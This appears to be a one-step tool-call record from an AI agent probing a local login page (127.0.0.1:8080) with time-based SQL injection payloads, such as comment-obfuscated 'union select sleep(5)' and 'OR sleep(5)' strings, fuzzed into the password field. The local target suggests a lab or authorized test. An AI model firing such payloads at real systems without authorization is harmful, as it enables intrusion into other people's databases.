# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"password":"{{params(pw)}}","username":"admin"},"fuzztag":true,"max-requests":3,"method":"POST","url":"http://127.0.0.1:8080/login.php","variables":{"pw":["x'/**/union/**/select/**/sleep(5)#","x'/**/OR/**/sleep(5)#","x"]}},"identifier":"login_time_sqli"}
```

